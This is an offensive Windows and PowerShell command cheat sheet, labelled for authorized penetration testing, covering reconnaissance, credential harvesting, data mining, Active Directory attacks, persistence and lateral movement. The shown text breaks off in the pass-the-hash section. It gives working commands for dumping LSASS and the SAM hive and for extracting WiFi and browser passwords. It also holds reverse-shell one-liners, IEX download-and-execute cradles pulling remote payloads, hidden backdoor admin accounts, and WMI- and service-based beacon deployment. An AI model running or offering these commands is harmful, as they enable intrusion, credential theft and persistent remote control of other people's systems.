# TERMINAL-COMMANDS

# WINDOWS & POWERSHELL OFFENSIVE COMMANDS — Complete Reference

**Classification: CONFIDENTIAL — Authorized Penetration Testing Only**

---

## Table of Contents

1. [System Reconnaissance](#1-system-reconnaissance)
2. [Credential Harvesting](#2-credential-harvesting)
3. [File & Data Mining](#3-file--data-mining)
4. [Network Scanning & Exploitation](#4-network-scanning--exploitation)
5. [Active Directory Attacks](#5-active-directory-attacks)
6. [Persistence & Backdoors](#6-persistence--backdoors)
7. [Lateral Movement](#7-lateral-movement)
8. [Exfiltration](#8-exfiltration)
9. [GitBash/Linux Commands for Windows](#9-gitbashlinux-commands-for-windows)
10. [Web & Internet Data Mining](#10-web--internet-data-mining)
11. [Full Attack Chains](#11-full-attack-chains)
12. [Report Generation](#12-report-generation)

---

## 1. System Reconnaissance

### 1.1 System Information Dump

```powershell
# === COMPLETE SYSTEM INFORMATION ===

# OS & Hardware
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type" /C:"Total Physical Memory" /C:"Available Physical Memory" /C:"Processor"
Get-ComputerInfo | Select-Object WindowsVersion, WindowsBuildLabEx, OsArchitecture, OsName, OsVersion, BiosSeralNumber, CsProcessors, CsTotalPhysicalMemory

# Installed Software
Get-WmiObject Win32_Product | Select-Object Name, Version, Vendor | Format-Table -AutoSize

# Running Processes
Get-Process | Sort-Object CPU -Descending | Select-Object -First 20 Name, CPU, WorkingSet64, StartTime
tasklist /v /fo csv

# Services
Get-Service | Where-Object {$_.Status -eq "Running"} | Select-Object Name, DisplayName, StartType
wmic service where state="running" get name,displayname,pathname,startname

# Scheduled Tasks
Get-ScheduledTask | Where-Object {$_.State -ne "Disabled"} | Select-Object TaskName, State, Actions
schtasks /query /fo LIST /v
```

### 1.2 Network Configuration

```powershell
# === NETWORK INFORMATION ===

# IP Configuration
ipconfig /all
Get-NetIPAddress | Select-Object IPAddress, InterfaceAlias, AddressFamily
Get-NetAdapter | Select-Object Name, Status, MacAddress, LinkSpeed

# Routing Table
route print
Get-NetRoute | Select-Object DestinationPrefix, NextHop, RouteMetric

# DNS Cache
ipconfig /displaydns
Get-DnsClientCache | Select-Object Entry, Data, Type

# ARP Table
arp -a
Get-NetNeighbor | Select-Object IPAddress, LinkLayerAddress, State

# Network Connections (listening ports)
netstat -ano | findstr LISTENING
Get-NetTCPConnection | Where-Object {$_.State -eq "Listen"} | Select-Object LocalAddress, LocalPort, OwningProcess
Get-NetUDPEndpoint | Select-Object LocalAddress, LocalPort, OwningProcess

# Firewall Rules
netsh advfirewall firewall show rule name=all dir=in
Get-NetFirewallRule | Where-Object {$_.Enabled -eq "True"} | Select-Object DisplayName, Direction, Action
```

### 1.3 User & Group Enumeration

```powershell
# === USER & GROUP ENUMERATION ===

# Local Users
net user
Get-LocalUser | Select-Object Name, Enabled, LastLogon, PasswordExpires, SID
wmic useraccount get name,sid,status,disabled,localaccount

# Local Groups & Members
net localgroup
Get-LocalGroup | Select-Object Name, Description
Get-LocalGroupMember Administrators | Select-Object Name, PrincipalSource, ObjectClass

# Current User Privileges
whoami /all
whoami /priv
whoami /groups

# Domain Info (if joined)
systeminfo | findstr /B /C:"Domain"
echo %USERDOMAIN%
nltest /dsgetdc:%USERDOMAIN%

# Logged in Users
query user
qwinsta
Get-WmiObject Win32_ComputerSystem | Select-Object UserName
```

### 1.4 Driver & Patch Audit

```powershell
# === DRIVERS & PATCHES ===

# Installed Drivers
driverquery /v /fo csv
Get-WmiObject Win32_PnPSignedDriver | Select-Object DeviceName, DriverVersion, DriverDate

# Missing Patches (via wmic)
wmic qfe list brief /format:table
Get-HotFix | Select-Object HotFixID, InstalledOn, InstalledBy, Description

# Check for known vulnerable software
Get-WmiObject Win32_Product | Where-Object {$_.Name -match "Java|Adobe|Flash|TeamViewer|WinRAR|7-Zip|VLC"} | Select-Object Name, Version, Vendor
```

---

## 2. Credential Harvesting

### 2.1 Windows Credential Manager

```powershell
# === WINDOWS CREDENTIAL MANAGER ===

# Windows Credential Manager
cmdkey /list
Get-StoredCredential

# Vault Creds (requires vaultcli)
vaultcli /listcreds:"Windows Credentials" /all
dir %APPDATA%\Microsoft\Credentials\
dir %LOCALAPPDATA%\Microsoft\Credentials\

# RunAs Saved Credentials
cmdkey /list | findstr "Target"

# Web Credentials
dir %LOCALAPPDATA%\Microsoft\Internet Explorer\*
dir %APPDATA%\Microsoft\Internet Explorer\*
```

### 2.2 Browser Credential Extraction

```powershell
# === BROWSER CREDENTIAL EXTRACTION ===

# Chrome passwords location
dir "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"

# Firefox profiles
dir "$env:APPDATA\Mozilla\Firefox\Profiles\"

# Edge passwords
dir "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\"

# Opera passwords
dir "$env:APPDATA\Opera Software\Opera Stable\"

# Chrome saved credit cards
dir "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Web Data"

# Copy Chrome Login Data to readable location
copy "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" "$env:TEMP\chrome_logins.db"

# Query with SQLite (if sqlite3.exe available)
# sqlite3 "$env:TEMP\chrome_logins.db" "SELECT origin_url, username_value, password_value FROM logins;"
```

### 2.3 SAM & LSASS Dumping

```powershell
# === SAM & LSASS DUMPING ===

# SAM Registry Hive (requires admin)
reg save hklm\sam %TEMP%\sam.save
reg save hklm\system %TEMP%\system.save
reg save hklm\security %TEMP%\security.save

# LSASS Memory Dump (via Task Manager or procdump)
# Method 1: Task Manager (GUI)
# Task Manager > Details > lsass.exe > Create dump file

# Method 2: procdump (Sysinternals)
# procdump.exe -accepteula -ma lsass.exe %TEMP%\lsass.dmp

# Method 3: comsvcs.dll (built-in)
rundll32 C:\windows\system32\comsvcs.dll, MiniDump "lsass.exe" %TEMP%\lsass.dmp full

# Method 4: PowerShell
Get-Process lsass | Select-Object Id
# Then use MiniDumpWriteDump via API calls

# Mimikatz (if available)
# mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
```

### 2.4 WiFi Password Extraction

```powershell
# === WIFI PASSWORDS ===

# List all saved WiFi profiles
netsh wlan show profiles
Get-WmiObject -Class MSFT_NetConnectionProfile | Select-Object Name, InterfaceAlias

# Export SSID and password for each profile
netsh wlan show profiles | Select-String "All User Profile" | ForEach-Object {
    $ssid = $_ -replace ".*:\s+", ""
    $ssid = $ssid.Trim()
    netsh wlan show profile name="$ssid" key=clear | Select-String "Key Content"
}

# One-liner to dump all WiFi passwords
powershell -Command "netsh wlan show profiles | Select-String 'All User Profile' | ForEach-Object { $p = ($_ -split ':')[1].Trim(); netsh wlan show profile name=`"$p`" key=clear | Select-String 'Key Content' }"

# Export to file
(netsh wlan show profiles) -match ":" | ForEach-Object { $ssid = ($_ -split ":")[1].Trim(); $pass = (netsh wlan show profile name=$ssid key=clear | Select-String "Key Content") -replace ".*:\s+", ""; "$ssid : $pass" } | Out-File -FilePath "$env:TEMP\wifi_passwords.txt"
```

### 2.5 PowerShell History & Sensitive Files

```powershell
# === HISTORY & SENSITIVE FILES ===

# PowerShell History
Get-Content (Get-PSReadLineOption).HistorySavePath
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# Command Prompt History
type %USERPROFILE%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# Recent Documents
Get-ChildItem "$env:USERPROFILE\Recent" -ErrorAction SilentlyContinue | Select-Object Name, LastWriteTime

# Sensitive files in common locations
Get-ChildItem -Path $env:USERPROFILE -Recurse -Include *.txt,*.csv,*.xls,*.xlsx,*.doc,*.docx,*.pdf,*.kdbx,*.key,*.pem,*.ppk -ErrorAction SilentlyContinue | Where-Object {$_.Length -gt 100 -and $_.Length -lt 10000000} | Select-Object FullName, Length, LastWriteTime | Out-GridView

# Search for files containing "password"
Get-ChildItem -Path $env:USERPROFILE -Recurse -File | Select-String -Pattern "password|passwd|pwd|secret|credential" -SimpleMatch -ErrorAction SilentlyContinue | Select-Object Path, LineNumber, Line
```

---

## 3. File & Data Mining

### 3.1 Comprehensive File Search

```powershell
# === COMPREHENSIVE FILE SEARCH ===

# Find all files with extensions of interest
Get-ChildItem -Path C:\ -Recurse -Include *.kdbx,*.kdb,*.key,*.pem,*.ppk,*.ovpn,*.rdp,*.vnc,*.vpn,*.pfx,*.p12,*.jks,*.cer,*.crt,*.pfx,*.pub,*.gpg,*.asc -ErrorAction SilentlyContinue | Select-Object FullName, Length, LastWriteTime | Export-Csv -Path "$env:TEMP\sensitive_files.csv" -NoTypeInformation

# Find configuration files
Get-ChildItem -Path C:\ -Recurse -Include *.config,*.conf,*.cfg,*.ini,*.env,*.yml,*.yaml,*.xml,*.json -ErrorAction SilentlyContinue | Select-Object FullName, Length | Where-Object {$_.Length -lt 100000} | Export-Csv -Path "$env:TEMP\config_files.csv" -NoTypeInformation

# Find backup files
Get-ChildItem -Path C:\ -Recurse -Include *.bak,*.backup,*.old,*.orig,*.copy,*.swp,*.tmp -ErrorAction SilentlyContinue | Select-Object FullName, Length, LastWriteTime | Export-Csv -Path "$env:TEMP\backup_files.csv" -NoTypeInformation

# Find database files
Get-ChildItem -Path C:\ -Recurse -Include *.sql,*.sqlite,*.db,*.mdf,*.ldf,*.accdb,*.mdb,*.dbf -ErrorAction SilentlyContinue | Select-Object FullName, Length | Export-Csv -Path "$env:TEMP\db_files.csv" -NoTypeInformation

# Find log files
Get-ChildItem -Path C:\ -Recurse -Include *.log,*.log.*,*.txt -ErrorAction SilentlyContinue | Where-Object {$_.Length -gt 1000 -and $_.Length -lt 100MB} | Select-Object FullName, Length, LastWriteTime | Export-Csv -Path "$env:TEMP\log_files.csv" -NoTypeInformation
```

### 3.2 String Mining in Files

```powershell
# === STRING MINING IN FILES ===

# Search for passwords in all files
Get-ChildItem -Path C:\ -Recurse -File -ErrorAction SilentlyContinue | Select-String -Pattern "password\s*[=:]\s*\S+|passwd\s*[=:]\s*\S+|PASSWORD\s*[=:]\s*\S+" -ErrorAction SilentlyContinue | Select-Object Path, LineNumber, Line | Export-Csv -Path "$env:TEMP\password_hits.csv" -NoTypeInformation

# Search for connection strings
Get-ChildItem -Path C:\ -Recurse -File -ErrorAction SilentlyContinue | Select-String -Pattern "connection[\s_]*string\s*[=:]|Server\s*[=:].*Database\s*[=:]|Data Source\s*[=:]" -ErrorAction SilentlyContinue | Select-Object Path, LineNumber, Line | Export-Csv -Path "$env:TEMP\connection_strings.csv" -NoTypeInformation

# Search for API keys
Get-ChildItem -Path C:\ -Recurse -File -ErrorAction SilentlyContinue | Select-String -Pattern "api[\s_]*key\s*[=:]\s*\S+|apikey\s*[=:]\s*\S+|API_KEY\s*[=:]\s*\S+" -ErrorAction SilentlyContinue | Select-Object Path, LineNumber, Line | Export-Csv -Path "$env:TEMP\api_keys.csv" -NoTypeInformation

# Search for tokens
Get-ChildItem -Path C:\ -Recurse -File -ErrorAction SilentlyContinue | Select-String -Pattern "token\s*[=:]\s*\S+|access_token\s*[=:]\s*\S+|bearer\s+\S+" -ErrorAction SilentlyContinue | Select-Object Path, LineNumber, Line | Export-Csv -Path "$env:TEMP\tokens.csv" -NoTypeInformation

# Search for IP addresses
Get-ChildItem -Path C:\Users -Recurse -File -ErrorAction SilentlyContinue | Select-String -Pattern "\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b" -ErrorAction SilentlyContinue | Select-Object Path, LineNumber, Line | Export-Csv -Path "$env:TEMP\ip_addresses.csv" -NoTypeInformation

# Search for email addresses
Get-ChildItem -Path C:\Users -Recurse -File -ErrorAction SilentlyContinue | Select-String -Pattern "\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b" -ErrorAction SilentlyContinue | Select-Object Path, LineNumber, Line | Export-Csv -Path "$env:TEMP\emails.csv" -NoTypeInformation

# Search for credit card numbers (Luhn)
Get-ChildItem -Path C:\Users -Recurse -File -ErrorAction SilentlyContinue | Select-String -Pattern "\b(?:\d[ -]*?){13,16}\b" -ErrorAction SilentlyContinue | Where-Object {$_.Line -match '\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13}|6011[0-9]{12}|3(?:0[0-5]|[68][0-9])[0-9]{11})\b'} | Select-Object Path, LineNumber, Line | Export-Csv -Path "$env:TEMP\credit_cards.csv" -NoTypeInformation

# Search for SSNs (US Social Security Numbers)
Get-ChildItem -Path C:\Users -Recurse -File -ErrorAction SilentlyContinue | Select-String -Pattern "\b(?!000|666|9\d{2})\d{3}-(?!00)\d{2}-(?!0000)\d{4}\b" -ErrorAction SilentlyContinue | Select-Object Path, LineNumber, Line | Export-Csv -Path "$env:TEMP\ssns.csv" -NoTypeInformation
```

### 3.3 PowerShell Transcripts & Log Mining

```powershell
# === TRANSCRIPT & LOG MINING ===

# PowerShell Transcripts
Get-ChildItem -Path "$env:USERPROFILE\Documents" -Recurse -Filter "*transcript*" -ErrorAction SilentlyContinue | ForEach-Object { Get-Content $_.FullName }

# Windows Event Log: PowerShell Operational (script block logging)
Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" -MaxEvents 100 | Where-Object {$_.Id -eq 4104} | Select-Object TimeCreated, Message

# Security Log: Logon events
Get-WinEvent -LogName Security -MaxEvents 100 | Where-Object {$_.Id -eq 4624} | Select-Object TimeCreated, @{n='User';e={$_.Properties[5].Value}}

# RDP Connections
Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" -MaxEvents 50 | Select-Object TimeCreated, Id, Message

# PowerShell Console History
Get-Content "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -ErrorAction SilentlyContinue
```

### 3.4 Registry Mining

```powershell
# === REGISTRY MINING ===

# Stored passwords in registry
Get-ChildItem -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | Get-ItemProperty | Select-Object *
Get-ChildItem -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" | Get-ItemProperty
Get-ChildItem -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" | Get-ItemProperty

# Search registry for passwords
Get-ChildItem -Path HKLM:\ -Recurse -ErrorAction SilentlyContinue | Get-ItemProperty | Where-Object {$_.PSObject.Properties -match "password|secret|token|key"} -ErrorAction SilentlyContinue

# Uninstall strings (reveals installed software paths)
Get-ChildItem -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall" | Get-ItemProperty | Select-Object DisplayName, InstallLocation, UninstallString

# Network list (saved WiFi networks)
Get-ChildItem -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkList\Profiles" | Get-ItemProperty | Select-Object ProfileName, Description

# MRU (Most Recently Used) Lists
Get-ChildItem -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs" | Get-ItemProperty
```

---

## 4. Network Scanning & Exploitation

### 4.1 Port Scanning (Native Windows)

```powershell
# === PORT SCANNING ===

# Test single host/port
Test-NetConnection -ComputerName 192.168.1.1 -Port 445
tnc 192.168.1.1 -Port 3389

# Quick port scan using Test-NetConnection (PowerShell 4+)
1..1024 | ForEach-Object { $port = $_; $result = Test-NetConnection -ComputerName 192.168.1.1 -Port $port -WarningAction SilentlyContinue -ErrorAction SilentlyContinue; if ($result.TcpTestSucceeded) { Write-Output "Port $port open" } }

# Using netstat to find listening services
netstat -ano | findstr LISTENING
Get-NetTCPConnection -State Listen | Select-Object LocalAddress, LocalPort, OwningProcess, @{n='ProcessName';e={(Get-Process -Id $_.OwningProcess).ProcessName}}

# SMB shares enumeration
net view \\192.168.1.1
Get-SmbShare -CimSession 192.168.1.1 -ErrorAction SilentlyContinue

# SNMP enumeration (if enabled)
Get-WmiObject -Class Win32_NetworkAdapterConfiguration -ComputerName 192.168.1.1 -ErrorAction SilentlyContinue

# RPC endpoint mapper
$rpc = [activator]::CreateInstance([type]::GetTypeFromProgID("IADs", "192.168.1.1"))
```

### 4.2 Advanced Port Scanning (via .NET)

```powershell
# === .NET PORT SCANNER ===

# Fast TCP port scanner (multi-threaded)
$target = "192.168.1.1"
$ports = 1..1024
$openPorts = @()

$ports | ForEach-Object -Parallel {
    $port = $_
    $client = New-Object System.Net.Sockets.TcpClient
    $connect = $client.BeginConnect($using:target, $port, $null, $null)
    $timeout = $connect.AsyncWaitHandle.WaitOne(100, $false)
    if ($timeout -and $client.Connected) {
        $openPort = [PSCustomObject]@{ Port = $port; Status = "OPEN" }
        Write-Output $openPort
    }
    $client.Close()
} -ThrottleLimit 100

# Subnet sweep
$subnet = "192.168.1"
1..254 | ForEach-Object -Parallel {
    $ip = "$using:subnet.$_"
    $ping = Test-Connection -ComputerName $ip -Count 1 -Quiet -ErrorAction SilentlyContinue
    if ($ping) {
        [PSCustomObject]@{ IP = $ip; Status = "ALIVE" }
    }
} -ThrottleLimit 50

# Service version detection (via socket)
function Test-PortVersion {
    param($host, $port)
    $client = New-Object System.Net.Sockets.TcpClient
    try {
        $client.Connect($host, $port)
        $stream = $client.GetStream()
        $stream.ReadTimeout = 1000
        $buffer = New-Object byte[] 1024
        $stream.Read($buffer, 0, $buffer.Length) | Out-Null
        $banner = [System.Text.Encoding]::ASCII.GetString($buffer).Trim([char]0)
        return $banner
    } catch { return $null }
    finally { $client.Close() }
}
```

### 4.3 SMB Enumeration & Exploitation

```powershell
# === SMB ENUMERATION ===

# Enumerate SMB shares
net view /all
Get-SmbShare | Select-Object Name, Path, Description, ShareType

# Connect to hidden admin shares
net use Z: \\192.168.1.1\C$ /user:Administrator Password123
net use \\192.168.1.1\IPC$ /user:"" ""

# SMB version detection
Get-SmbConnection
Get-SmbServerConfiguration | Select-Object EnableSMB1Protocol, EnableSMB2Protocol

# PSExec (Sysinternals)
psexec \\192.168.1.1 -u Administrator -p Password123 cmd

# SMBexec style commands
wmic /node:192.168.1.1 /user:Administrator /password:Password123 process call create "cmd.exe /c whoami > C:\temp\out.txt"
```

### 4.4 RDP Enumeration

```powershell
# === RDP ENUMERATION ===

# Check if RDP is enabled
Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server" -Name fDenyTSConnections

# Enable RDP (if admin and needed)
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server" -Name fDenyTSConnections -Value 0
Enable-NetFirewallRule -DisplayGroup "Remote Desktop"

# List RDP sessions
qwinsta /server:192.168.1.1
query session /server:192.168.1.1

# RDP connection history
Get-ChildItem -Path "HKCU:\Software\Microsoft\Terminal Server Client\Servers" | Get-ItemProperty | Select-Object UsernameHint, *
```

### 4.5 PowerShell Remoting

```powershell
# === POWERSHELL REMOTING ===

# Enable PSRemoting (local)
Enable-PSRemoting -Force

# One-to-one remote session
Enter-PSSession -ComputerName 192.168.1.1 -Credential (Get-Credential)

# One-to-many (execute command on multiple hosts)
Invoke-Command -ComputerName 192.168.1.1,192.168.1.2 -ScriptBlock { whoami; hostname } -Credential (Get-Credential)

# Remote registry access
$reg = [Microsoft.Win32.RegistryKey]::OpenRemoteBaseKey('LocalMachine', '192.168.1.1')

# WMI remote commands
Get-WmiObject -Class Win32_Process -ComputerName 192.168.1.1 -Credential (Get-Credential)
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c whoami > C:\temp\out.txt" -ComputerName 192.168.1.1

# WinRM one-liner
winrs -r:192.168.1.1 -u:Administrator -p:Password123 "whoami && hostname && ipconfig"
```

---

## 5. Active Directory Attacks

### 5.1 AD Enumeration

```powershell
# === ACTIVE DIRECTORY ENUMERATION ===

# Basic domain info
Get-ADDomain
Get-ADDomainController
([ADSI]"LDAP://RootDSE").distinguishedName

# Domain Users
Get-ADUser -Filter * -Properties * | Select-Object SamAccountName, UserPrincipalName, Enabled, LastLogonDate, PasswordLastSet, PasswordNeverExpires, MemberOf

# Domain Computers
Get-ADComputer -Filter * -Properties * | Select-Object Name, OperatingSystem, IPv4Address, LastLogonDate

# Domain Groups
Get-ADGroup -Filter * | Select-Object Name, GroupCategory, GroupScope, Members
Get-ADGroupMember -Identity "Domain Admins" | Select-Object Name, SamAccountName, ObjectClass

# Domain Admins
Get-ADGroupMember -Identity "Domain Admins" | ForEach-Object { Get-ADUser -Identity $_.DistinguishedName -Properties * }

# Service Accounts (SPNs — Kerberoastable)
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName, SamAccountName, PasswordLastSet

# Trust Relationships
Get-ADTrust -Filter *
nltest /domain_trusts

# GPO Enumeration
Get-ADGroupPolicy -Filter * | Select-Object DisplayName, DC, Created, Modified
```

### 5.2 Kerberos Attacks

```powershell
# === KERBEROS ATTACKS ===

# Request TGS for kerberoasting (requires domain creds)
Add-Type -AssemblyName System.IdentityModel
# Using setspn to find SPNs
setspn -T corp.local -Q */*

# ASREPRoast — Find users without pre-authentication
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} -Properties DoesNotRequirePreAuth, SamAccountName, UserPrincipalName

# Kerberos ticket enumeration
klist
klist sessions
klist tgt

# Purge tickets
klist purge
```

### 5.3 DCSync & Domain Replication

```powershell
# === DCSYNC ===

# Using mimikatz (if available)
# mimikatz.exe "lsadump::dcsync /domain:corp.local /user:krbtgt" exit
# mimikatz.exe "lsadump::dcsync /domain:corp.local /user:Administrator" exit

# Using impacket (if available via GitBash)
# impacket-secretsdump -just-dc corp.local/Administrator:Password123@192.168.1.1
# impacket-secretsdump -hashes :NTLM_HASH corp.local/Administrator@192.168.1.1
```

### 5.4 BloodHound Data Collection

```powershell
# === BLOODHOUND COLLECTOR ===

# Using SharpHound.ps1
# Invoke-BloodHound -CollectionMethod All -Domain corp.local -ZipFileName loot.zip

# Using SharpHound.exe (if available)
# SharpHound.exe -c All -d corp.local --zipfilename loot

# Manual LDAP queries
Get-ADObject -Filter {ObjectClass -eq "user" -or ObjectClass -eq "computer" -or ObjectClass -eq "group"} -Properties * | Export-Clixml -Path "$env:TEMP\ad_objects.xml"
```

---

## 6. Persistence & Backdoors

### 6.1 Startup Persistence

```powershell
# === STARTUP PERSISTENCE ===

# Registry Run Keys
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "Backdoor" -Value "C:\Windows\System32\cmd.exe /c calc.exe"
Set-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "Backdoor" -Value "powershell.exe -NoP -W Hidden -c `$client = New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444);`$stream = `$client.GetStream();[byte[]]`$bytes = 0..65535|%{0};while((`$i = `$stream.Read(`$bytes, 0, `$bytes.Length)) -ne 0){;`$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(`$bytes,0, `$i);`$sendback = (iex `$data 2>&1 | Out-String );`$sendback2 = `$sendback + 'PS ' + (pwd).Path + '> ';`$sendbyte = ([text.encoding]::ASCII).GetBytes(`$sendback2);`$stream.Write(`$sendbyte,0,`$sendbyte.Length);`$stream.Flush()};`$client.Close()"

# Startup Folder
Copy-Item -Path "C:\Tools\beacon.exe" -Destination "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\svchost.exe"

# Scheduled Task
$action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoP -W Hidden -c IEX(New-Object Net.WebClient).DownloadString('http://10.0.0.1/payload.ps1')"
$trigger = New-ScheduledTaskTrigger -AtLogOn
Register-ScheduledTask -TaskName "UpdaterTask" -Action $action -Trigger $trigger -RunLevel Highest

# WMI Event Subscription (permanent)
$filterArgs = @{Name='PersistenceFilter'; EventNameSpace='root\cimv2'; QueryLanguage='WQL'; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}
$filter = Set-WmiInstance -Class __EventFilter -Namespace root\subscription -Arguments $filterArgs
$consumerArgs = @{Name='PersistenceConsumer'; CommandLineTemplate="powershell.exe -NoP -W Hidden -e BASE64_ENCODED_PAYLOAD"}
$consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace root\subscription -Arguments $consumerArgs
$bindArgs = @{Filter=$filter; Consumer=$consumer}
$bind = Set-WmiInstance -Class __FilterToConsumerBinding -Namespace root\subscription -Arguments $bindArgs
```

### 6.2 Backdoor Users

```powershell
# === BACKDOOR USERS ===

# Create local admin
net user backdoor Password123! /add
net localgroup Administrators backdoor /add
net localgroup "Remote Desktop Users" backdoor /add

# Create hidden user (ends with $)
net user backdoor$ Password123! /add
net localgroup Administrators backdoor$ /add

# Domain user
New-ADUser -Name "svc_backup" -SamAccountName "svc_backup" -UserPrincipalName "svc_backup@corp.local" -AccountPassword (ConvertTo-SecureString "Password123!" -AsPlainText -Force) -Enabled $true
Add-ADGroupMember -Identity "Domain Admins" -Members "svc_backup"
Add-ADGroupMember -Identity "Enterprise Admins" -Members "svc_backup"
```

### 6.3 Reverse Shells (One-Liners)

```powershell
# === REVERSE SHELLS ===

# PowerShell reverse shell
powershell -NoP -W Hidden -c "$c=New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb+'PS '+(pwd).Path+'> ';$sbb=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbb,0,$sbb.Length);$s.Flush()};$c.Close()"

# Base64 encoded PowerShell reverse shell
$client = New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
# Encode: [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('SCRIPT_HERE'))

# Netcat reverse shell (if nc.exe available)
nc.exe -e cmd.exe 10.0.0.1 4444

# CMD reverse shell
powershell -c "$c=New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(cmd /c $d 2>&1 | Out-String );$sb2=$sb+'CMD '+(pwd).Path+'> ';$sbb=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbb,0,$sbb.Length);$s.Flush()};$c.Close()"

# One-liner (single line for command injection)
powershell -NoP -W Hidden -e SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADEAMAAuADAALgAwAC4AMQA6ADgAMAAwADAALwBwAGEAeQBsAG8AYQBkAC4AcABzADEAJwApAA==
```

---

## 7. Lateral Movement

### 7.1 WMI Lateral Movement

```powershell
# === WMI LATERAL MOVEMENT ===

# Execute command via WMI
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c whoami > \\192.168.1.1\C$\temp\out.txt" -ComputerName 192.168.1.1 -Credential (Get-Credential)

# WMI PowerShell remote
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "powershell.exe -NoP -W Hidden -c `$c=New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444);`$s=`$c.GetStream();[byte[]]`$b=0..65535|%{0};while((`$i=`$s.Read(`$b,0,`$b.Length))-ne 0){;`$d=(New-Object Text.ASCIIEncoding).GetString(`$b,0,`$i);`$sb=(iex `$d 2>&1 | Out-String );`$sb2=`$sb+'PS '+(pwd).Path+'> ';`$sbb=([text.encoding]::ASCII).GetBytes(`$sb2);`$s.Write(`$sbb,0,`$sbb.Length);`$s.Flush()};`$c.Close()" -ComputerName 192.168.1.1

# WMI service creation
Invoke-WmiMethod -Class Win32_Service -Name Create -ArgumentList @{
    Name = "BackdoorSvc"
    DisplayName = "Windows Update Service"
    PathName = "powershell.exe -NoP -W Hidden -c IEX(New-Object Net.WebClient).DownloadString('http://10.0.0.1/payload.ps1')"
    ServiceType = 16
    StartMode = "Auto"
} -ComputerName 192.168.1.1
```

### 7.2 SMB Lateral Movement

```powershell
# === SMB LATERAL MOVEMENT ===

# Copy file via admin share
Copy-Item -Path "C:\Tools\beacon.exe" -Destination "\\192.168.1.1\C$\Windows\Temp\beacon.exe" -Force

# Execute via scheduled task remotely
$session = New-CimSession -ComputerName 192.168.1.1
$action = New-ScheduledTaskAction -Execute "C:\Windows\Temp\beacon.exe"
$trigger = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1)
Register-ScheduledTask -CimSession $session -TaskName "UpgradeTask" -Action $action -Trigger $trigger

# Execute via WMI
Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine="C:\Windows\Temp\beacon.exe"} -CimSession $session

# PsExec style (using built-in tools)
sc \\192.168.1.1 create BackdoorSvc binPath= "cmd.exe /c C:\Windows\Temp\beacon.exe"
sc \\192.168.1.1 start BackdoorSvc
sc \\192.168.1.1 delete BackdoorSvc
```

### 7.3 Pass-the-Hash

```powershell
# === PASS-THE-HASH ===

# Using mimikatz (if available)
